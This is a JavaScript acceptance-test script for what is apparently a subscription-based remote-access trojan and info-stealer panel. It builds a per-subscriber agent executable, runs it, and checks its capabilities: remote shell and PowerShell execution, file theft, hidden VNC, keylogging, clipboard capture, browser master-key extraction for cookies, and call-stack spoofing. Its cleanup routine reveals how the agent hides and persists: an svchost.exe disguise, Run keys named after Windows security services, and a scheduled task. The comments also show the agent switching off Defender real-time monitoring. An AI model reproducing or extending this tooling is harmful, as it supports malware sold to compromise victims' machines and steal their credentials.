// language: JavaScript (ESM), file: tools/acceptance.mjs
// Aceitacao de um build inteiro, do zero ao alvo registrado, em um comando:
//
//   node tools/acceptance.mjs
//
// Sobe um painel isolado (%TEMP%), cria assinante, baixa o exe por /x,
// executa, confere registro, roda comandos, vence a assinatura e confirma
// que o agente e cortado. No fim apaga tudo e imprime PASS/FAIL por etapa.
//
// Nao toca no banco de producao: usa NEXUS_DATA temporario.

import { spawn, spawnSync, execFileSync } from 'node:child_process';
import fs from 'node:fs';
import crypto from 'node:crypto';
import os from 'node:os';
import path from 'node:path';
import { DatabaseSync } from 'node:sqlite';

const RAIZ = path.resolve(process.argv[2] || '.');
const PORTA = 8910 + Math.floor(Math.random() * 60);
const TOKEN = 'acc' + Math.floor(Math.random() * 1e6);
const BASE = `http://127.0.0.1:${PORTA}`;
const DIR = fs.mkdtempSync(path.join(os.tmpdir(), '2p-acc-'));
const NODE = process.execPath;

let passou = 0;
let pulados = 0;
let falhou = 0;
const ADMIN = temAdmin();
function check(nome, ok, detalhe = '') {
  if (ok) { passou += 1; console.log('  ok   ' + nome + (detalhe ? '  (' + detalhe + ')' : '')); }
  else { falhou += 1; console.log('  FAIL ' + nome + (detalhe ? '  (' + detalhe + ')' : '')); }
}

// Teste que depende de privilegio nao pode virar falha vermelha: vira skip
// declarado. Sem isso o hosts (que escreve em drivers\etc\hosts) reprovava
// sempre que a suite rodava sem administrador.
function pular(nome, motivo) {
  pulados += 1;
  console.log('  skip ' + nome + '  (' + motivo + ')');
}

function temAdmin() {
  try {
    const r = spawnSync('net', ['session'], { stdio: 'ignore', windowsHide: true });
    return r && r.status === 0;
  } catch (e) {
    return false;
  }
}

// painel precisa do payload para servir /api/stage
for (const arquivo of ['payload.bin', 'payload_key.h', 'base.exe']) {
  const origem = path.join(RAIZ, 'data', arquivo);
  if (fs.existsSync(origem)) fs.copyFileSync(origem, path.join(DIR, arquivo));
}

// No modo portatil a chave do payload vive dentro do banco (pack_meta), nao em
// data/payload_key.h. Sem ela o /api/stage devolve 503 e o agente nunca nasce.
if (!fs.existsSync(path.join(DIR, 'payload_key.h'))) {
  const banco_raiz = [path.join(RAIZ, 'data', 'nexus.db'), path.join(RAIZ, 'nexus.db')]
    .find((caminho) => fs.existsSync(caminho));
  if (banco_raiz) {
    try {
      const copia = path.join(DIR, 'origem.db');
      fs.copyFileSync(banco_raiz, copia);
      const banco = new DatabaseSync(copia, { readOnly: true });
      const linha = banco.prepare("SELECT valor FROM pack_meta WHERE chave = 'payload_key'").get();
      banco.close();
      fs.rmSync(copia, { force: true });
      if (linha && linha.valor) {
        fs.writeFileSync(path.join(DIR, 'payload_key.h'), Buffer.from(linha.valor, 'base64'));
        console.log('  (chave do payload recuperada do banco embutido)');
      }
    } catch { /* sem pack_meta: modo pasta usa o arquivo */ }
  }
}

const painel = spawn(NODE, [path.join(RAIZ, 'server.mjs')], {
  cwd: RAIZ,
  env: {
    ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0',
    NEXUS_PORT: String(PORTA),
    NEXUS_DATA: DIR,
    NEXUS_TOKEN: TOKEN,
    NEXUS_PUBLIC_URL: BASE,
    NEXUS_SOCKS: '0',
  },
  stdio: 'ignore',
});

async function esperar(ms) { return new Promise((r) => setTimeout(r, ms)); }
async function pronto() {
  for (let i = 0; i < 60; i += 1) {
    try { await fetch(BASE + '/api/status'); return true; } catch { await esperar(250); }
  }
  return false;
}

async function json(caminho, opcoes = {}) {
  const resposta = await fetch(BASE + caminho, opcoes);
  const texto = await resposta.text();
  try { return { status: resposta.status, corpo: JSON.parse(texto) }; }
  catch { return { status: resposta.status, corpo: texto }; }
}

async function main() {
  check('painel sobe', await pronto());

  const criado = await json('/api/admin/tenant?token=' + TOKEN, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ action: 'create', name: 'Aceitacao', days: 30 }),
  });
  const assinante = criado.corpo && criado.corpo.token ? criado.corpo : null;
  check('assinante criado', Boolean(assinante), assinante ? assinante.id : 'sem token');
  if (!assinante) return;

  const exe = path.join(DIR, 'alvo.exe');
  const download = await fetch(BASE + '/x?token=' + assinante.token);
  const bytes = Buffer.from(await download.arrayBuffer());
  fs.writeFileSync(exe, bytes);
  check('exe do assinante gerado', download.status === 200 && bytes.length > 200 * 1024,
        Math.round(bytes.length / 1024) + ' KB');

  const ambiente = { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', GRABBER_CHILD_MODE: 'agent', GRABBER_AGENT_NO_INSTALL: '1' };
  delete ambiente.GRABBER_AGENT_SERVER_URL;
  delete ambiente.GRABBER_AGENT_TOKEN;
  const alvo = spawn(exe, [], { env: ambiente, stdio: 'ignore', windowsHide: true });

  let id = null;
  for (let i = 0; i < 40; i += 1) {
    await esperar(500);
    const lista = await json('/api/clients?token=' + TOKEN);
    if (lista.corpo && Array.isArray(lista.corpo.clients) && lista.corpo.clients.length) {
      id = lista.corpo.clients[0].id;
      break;
    }
  }
  if (!id) {
    // diagnostico util: agente residual segura o mutex e o novo sai calado
    try {
      const saida = execFileSync('tasklist', ['/FI', 'IMAGENAME eq FINALIZAD0.exe', '/FO', 'CSV', '/NH'],
                                 { encoding: 'utf8' });
      if (/FINALIZAD0/i.test(saida)) {
        console.log('  dica: ha agente residual rodando - mate com:');
        console.log('        taskkill /IM FINALIZAD0.exe /F');
      }
    } catch { /* tasklist indisponivel */ }
  }
  check('agente registrou', Boolean(id), id || 'sem alvo');

  if (id) {
    async function comando(tipo, payload = {}) {
      const pedido = await json('/api/client/command?token=' + TOKEN, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ client: id, type: tipo, payload }),
      });
      const requestId = pedido.corpo && pedido.corpo.request_id;
      for (let i = 0; i < 40; i += 1) {
        await esperar(500);
        const r = await json(`/api/client/result?id=${requestId}&token=${TOKEN}`);
        if (r.corpo && r.corpo.pending === false) return r.corpo;
      }
      return null;
    }
    const info = await comando('sysinfo');
    check('comando sysinfo (conteudo)', Boolean(info && info.computer && info.windows),
          info ? info.computer + ' / ' + info.windows + ' / ' + info.cpus + ' cpus' : '');
    const navegacao = await comando('fs_list', { path: 'C:\\Windows' });
    check('fs_list (navega o disco do alvo)', Boolean(navegacao && Array.isArray(navegacao.entries) && navegacao.entries.length > 10),
          navegacao ? navegacao.entries.length + ' itens' : '');
    const leitura = await comando('fs_read', { path: 'C:\\Windows\\win.ini' });
    const alvoEscrita = path.join(DIR, 'escrita.txt');
    const texto = 'escrita pelo operador';
    const escrita = await comando('fs_write', { path: alvoEscrita, data: Buffer.from(texto, 'utf8').toString('base64') });
    check('fs_write (grava arquivo no alvo)', Boolean(escrita && escrita.ok && escrita.bytes === texto.length),
          escrita ? escrita.bytes + ' bytes' : '');
    const relido = await comando('fs_read', { path: alvoEscrita });
    check('fs_read do arquivo gravado', Boolean(relido && relido.ok && String(relido.content).includes('escrita pelo operador')));
    const baixado = await comando('fs_download', { path: alvoEscrita });
    check('fs_download (baixa do alvo)', Boolean(baixado && baixado.ok && baixado.size === texto.length),
          baixado ? baixado.size + ' bytes' : '');
    const pasta = path.join(DIR, 'pasta-teste');
    const criada = await comando('fs_mkdir', { path: pasta });
    check('fs_mkdir (cria pasta no alvo)', Boolean(criada && criada.ok));
    await comando('fs_write', { path: path.join(pasta, 'nota.txt'), content: 'pelo editor' });
    const editor = await comando('fs_read', { path: path.join(pasta, 'nota.txt') });
    check('fs_write com content (editor)', Boolean(editor && editor.ok && String(editor.content).includes('pelo editor')));
    const apagado = await comando('fs_delete', { path: alvoEscrita });
    check('fs_delete (apaga no alvo)', Boolean(apagado && apagado.ok));
    check('fs_read (le arquivo do alvo)', Boolean(leitura && leitura.ok && String(leitura.content || '').length > 10),
          leitura ? leitura.size + ' bytes' : '');
    // fs_hash: mesmo arquivo do alvo, hash conferido contra o disco local
    // (no ensaio o painel roda na mesma maquina que o agente).
    const hash = await comando('fs_hash', { path: 'C:\\Windows\\win.ini' });
    let esperado = '';
    try { esperado = crypto.createHash('sha256').update(fs.readFileSync('C:\\Windows\\win.ini')).digest('hex'); } catch { /* sem leitura */ }
    check('fs_hash (sha256 do arquivo)',
          Boolean(hash && hash.ok && /^[0-9a-f]{64}$/.test(hash.sha256 || '') && (!esperado || hash.sha256 === esperado)),
          hash && hash.sha256 ? hash.sha256.slice(0, 16) + '...' : 'sem resposta');
    // fs_download_range: primeiro bloco de 8 bytes de um arquivo conhecido
    const faixa = await comando('fs_download_range', { path: 'C:\\Windows\\win.ini', offset: 0, length: 8 });
    check('fs_download_range (bloco de 8 bytes)',
          Boolean(faixa && faixa.ok && faixa.size === 8 && faixa.offset === 0 &&
                  typeof faixa.data === 'string' && faixa.data.length > 0),
          faixa ? faixa.size + ' bytes eof=' + faixa.eof : 'sem resposta');
    // shell_pty: ConPTY de verdade (o filho ve um console, nao um pipe)
    const pty = await comando('shell_pty', { command: 'echo pty-ok', timeout: 25000 });
    check('shell_pty (ConPTY executa e captura)',
          Boolean(pty && pty.ok && String(pty.output || '').includes('pty-ok')),
          pty ? 'exit=' + pty.exit + ' cols=' + pty.cols + ' ' + String(pty.output || '').length + ' bytes' : 'sem resposta');
    check('comando shell', Boolean(await comando('shell', { command: 'echo ok' })));
    const spoof = await comando('spoof_probe');
    check('spoofing de call stack', Boolean(spoof && spoof.match), spoof ? 'ssn=' + spoof.ssn : '');
    const monitores = await comando('monitors');
    check('monitors', Boolean(monitores && Array.isArray(monitores.monitors)), monitores ? monitores.monitors.length + ' monitor(es)' : '');
    const arquivos = await comando('file_list', { path: 'C:\\Windows' });
    check('file_list', Boolean(arquivos && Array.isArray(arquivos.entries)), arquivos ? arquivos.entries.length + ' itens' : '');
    const processos = await comando('proc_list');
    check('proc_list', Boolean(processos && Array.isArray(processos.processes)), processos ? processos.processes.length + ' processos' : '');
    const clip = await comando('clip_status');
    check('clip_status', Boolean(clip));
    const janela = await comando('hvnc_start', { app: 'notepad.exe' });
    if (janela && janela.ok) {
      // O notepad moderno pode demorar a criar a janela; o capture_loop tambem
      // so publica depois do primeiro PrintWindow. Polling de ate 15 s.
      let quadro = null;
      for (let tentativa = 0; tentativa < 15; tentativa++) {
        await esperar(1000);
        quadro = await comando('hvnc_frame');
        if (quadro && quadro.n > 0) break;
      }
      check('hvnc_frame', Boolean(quadro && quadro.n > 0),
            quadro ? quadro.w + 'x' + quadro.h + ' n=' + quadro.n + ' err=' + (quadro.err || '-') +
                     ' active=' + quadro.active : '');
      await comando('hvnc_stop');
    } else {
      check('hvnc_frame', false, 'hvnc_start falhou');
    }
    // Diagnostico: quem respondeu o comando. Coleta de perfil (DPAPI, cookies)
    // so funciona no processo do usuario; se quem puxou a fila foi a copia
    // SYSTEM, a chave volta como erro e o teste tem que dizer isso.
    const quem = await comando('shell', { command: 'whoami' });
    const chave = await comando('abe_key');
    check('abe_key (master key)', Boolean(chave && chave.len === 32),
          chave ? (chave.len + ' bytes ' + (chave.error || '') + ' [' + String((quem && (quem.output || quem.stdout)) || '').trim() + ']')
                : 'sem resposta');

    console.log('  --  comandos de rotina  --');
    const persist = await comando('persist_status');
    check('persist_status (estado da persistencia)', Boolean(persist && persist.ok && persist.status),
          persist && persist.status ? JSON.stringify(persist.status).slice(0, 80) : '');

    const clip1 = await comando('clip_start');
    const clip2 = await comando('clip_status');
    const clip3 = await comando('clip_stop');
    check('clipboard start/status/stop', Boolean(clip1 && clip2 && clip3));

    const kl1 = await comando('keylog_live_start');
    const kl2 = await comando('keylog_live_stop');
    check('keylogger ao vivo start/stop', Boolean(kl1 && kl2));

    const pastaAcc = await comando('file_mkdir', { path: 'acc2p' });
    const escreveu = await comando('file_write', { path: 'acc2p/nota.txt', content: 'aceite-2p' });
    const leu = await comando('file_read', { path: 'acc2p/nota.txt' });
    const apagou = await comando('file_delete', { path: 'acc2p/nota.txt' });
    check('file_mkdir/write/read/delete',
          Boolean(pastaAcc && pastaAcc.ok && escreveu && escreveu.ok && leu && leu.ok && apagou && apagou.ok),
          leu && leu.content ? String(leu.content).slice(0, 40) : '');

    const ps = await comando('powershell', { script: 'Write-Output acc-ps', timeout: 30000 });
    check('powershell (executa script)', Boolean(ps && (ps.ok || ps.output || ps.stdout)));

    const cru = await comando('shell_raw', { command: 'echo acc-raw', timeout: 15000 });
    check('shell_raw (executa cru)', Boolean(cru && (cru.ok || cru.output || cru.stdout)));

    const reg = await comando('registry', { action: 'get', path: 'HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion', name: 'ProductName' });
    check('registry (le chave do alvo)', Boolean(reg && reg.ok), reg && reg.value ? String(reg.value).slice(0, 40) : '');

    const msg = await comando('msgbox', { texto: 'aceite 2p', titulo: '2Players' });
    check('msgbox (mensagem na tela do alvo)', Boolean(msg && msg.ok));


    const som = await comando('play_sound', {});
    check('play_sound (toca som no alvo)', Boolean(som && som.ok));


    const monitor = await comando('monitor_off', {});
    check('monitor_off (apaga a tela)', Boolean(monitor && monitor.ok));

    if (ADMIN) {
      
const hostsAdd = await comando('hosts', { ip: '127.0.0.1', host: 'acc.2p.local' });
      
const hostsDel = await comando('hosts', { ip: '127.0.0.1', host: 'acc.2p.local', remover: 1 });
      
check('hosts (adiciona e remove)', Boolean(hostsAdd && hostsAdd.ok && hostsDel && hostsDel.ok));
    } else {
      pular('hosts (adiciona e remove)', 'precisa de administrador para escrever no hosts');
    }


    // wallpaper e uma operacao de sessao: falha transitoria acontece. Tenta
    // duas vezes antes de reprovar (o mesmo teste passou e falhou entre duas
    // execucoes seguidas sem mudanca de codigo).
    let papel = await comando('wallpaper', { path: 'C:\\Windows\\Web\\Wallpaper\\Windows\\img0.jpg' });
    if (!papel || !papel.ok) papel = await comando('wallpaper', { path: 'C:\\Windows\\Web\\Wallpaper\\Windows\\img0.jpg' });
    check('wallpaper (troca papel de parede)', Boolean(papel && papel.ok));

    const abre = await comando('open_url', { url: 'about:blank' });
    check('open_url (abre URL no alvo)', Boolean(abre && abre.ok));

    const hstatus = await comando('hvnc_status');
    check('hvnc_status', Boolean(hstatus));

    console.log('  --  vencendo a assinatura  --');
    try {
      const banco = new DatabaseSync(path.join(DIR, 'nexus.db'));
      banco.prepare('UPDATE tenants SET expires_at = ?').run(Date.now() - 86400000);
      banco.close();
    } catch (error) { check('banco acessivel para vencer', false, String(error.message)); }
    await esperar(6000);
    const heartbeat = await fetch(`${BASE}/api/agent/heartbeat?token=${assinante.token}`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ id: 'agente-vencido' }),
    });
    check('assinatura vencida corta o agente', heartbeat.status === 401, 'status ' + heartbeat.status);
  }

  try { alvo.kill(); } catch { /* ignora */ }
}

// O agente do teste roda NESTA maquina (e o unico jeito de provar o fluxo
// inteiro). Ele se persiste sozinho, entao a limpeza precisa ser do mesmo
// tamanho: matar todas as copias, tirar Run/RunOnce, tarefa e arquivos.
// Sem isso o teste deixa um agente vivo apontando para uma porta morta.
function limpar_residuos() {
  const alvos = [
    path.join(process.env.LOCALAPPDATA || '', 'Microsoft', 'Windows', 'svchost.exe'),
    'C:\\Windows\\system32\\config\\systemprofile\\AppData\\Local\\Microsoft\\Windows\\svchost.exe',
  ];
  try {
    const saida = execFileSync('powershell.exe', ['-NoProfile', '-Command',
      "Get-CimInstance Win32_Process | Where-Object { $_.ExecutablePath -like '*AppData\\Local\\Microsoft\\Windows\\svchost.exe' } | ForEach-Object { $_.ProcessId }",
    ], { encoding: 'utf8', timeout: 20000 });
    for (const linha of saida.split(/\r?\n/)) {
      const pid = Number(linha.trim());
      if (pid) { try { execFileSync('taskkill.exe', ['/PID', String(pid), '/F'], { stdio: 'ignore', timeout: 10000 }); } catch { /* ignora */ } }
    }
  } catch { /* ignora */ }
  for (const chave of ['HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run',
                       'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce']) {
    for (const nome of ['SecurityHealthService', 'WindowsDefenderCache']) {
      try { execFileSync('reg.exe', ['delete', chave, '/v', nome, '/f'], { stdio: 'ignore', timeout: 10000 }); } catch { /* ignora */ }
    }
  }
  try {
    execFileSync('powershell.exe', ['-NoProfile', '-Command',
      "Get-ScheduledTask -ErrorAction SilentlyContinue | Where-Object { ($_.Actions | ForEach-Object { $_.Execute }) -like '*AppData\\Local\\Microsoft\\Windows\\svchost.exe' } | Unregister-ScheduledTask -Confirm:$false -ErrorAction SilentlyContinue",
    ], { stdio: 'ignore', timeout: 30000 });
  } catch { /* ignora */ }
  for (const alvo of alvos) {
    for (let tentativa = 0; tentativa < 5; tentativa++) {
      try { fs.rmSync(alvo, { force: true }); } catch { /* ignora */ }
      if (!fs.existsSync(alvo)) break;
      try { execFileSync('powershell.exe', ['-NoProfile', '-Command', 'Start-Sleep -Milliseconds 300'], { stdio: 'ignore', timeout: 5000 }); } catch { /* ignora */ }
    }
  }
  // Defesa em profundidade: mesmo com GRABBER_AGENT_NO_INSTALL o guard do
  // Defender nao deve ter rodado, mas se uma execucao antiga deixou as
  // preferencias desligadas, devolve o padrao. O servico WinDefend nao pode
  // ser reiniciado nem como SYSTEM (DACL protegida): o estado de tempo real
  // so volta apos um reboot, entao o teste pelo menos nao deixa a politica.
  try {
    execFileSync('powershell.exe', ['-NoProfile', '-Command',
      "Set-MpPreference -DisableRealtimeMonitoring $false -ErrorAction SilentlyContinue; Set-MpPreference -DisableBehaviorMonitoring $false -ErrorAction SilentlyContinue; Set-MpPreference -DisableIOAVProtection $false -ErrorAction SilentlyContinue",
    ], { stdio: 'ignore', timeout: 30000 });
  } catch { /* ignora */ }
}

try {
  await main();
} finally {
  try { painel.kill(); } catch { /* ignora */ }
  await esperar(500);
  try { limpar_residuos(); } catch { /* ignora */ }
  try { fs.rmSync(DIR, { recursive: true, force: true }); } catch { /* ignora */ }
  console.log(`\n${passou} ok, ${falhou} falha(s)`);
  if (pulados) console.log('  (' + pulados + ' teste(s) pulado(s) por falta de privilegio)');
  process.exit(falhou === 0 ? 0 : 1);
}
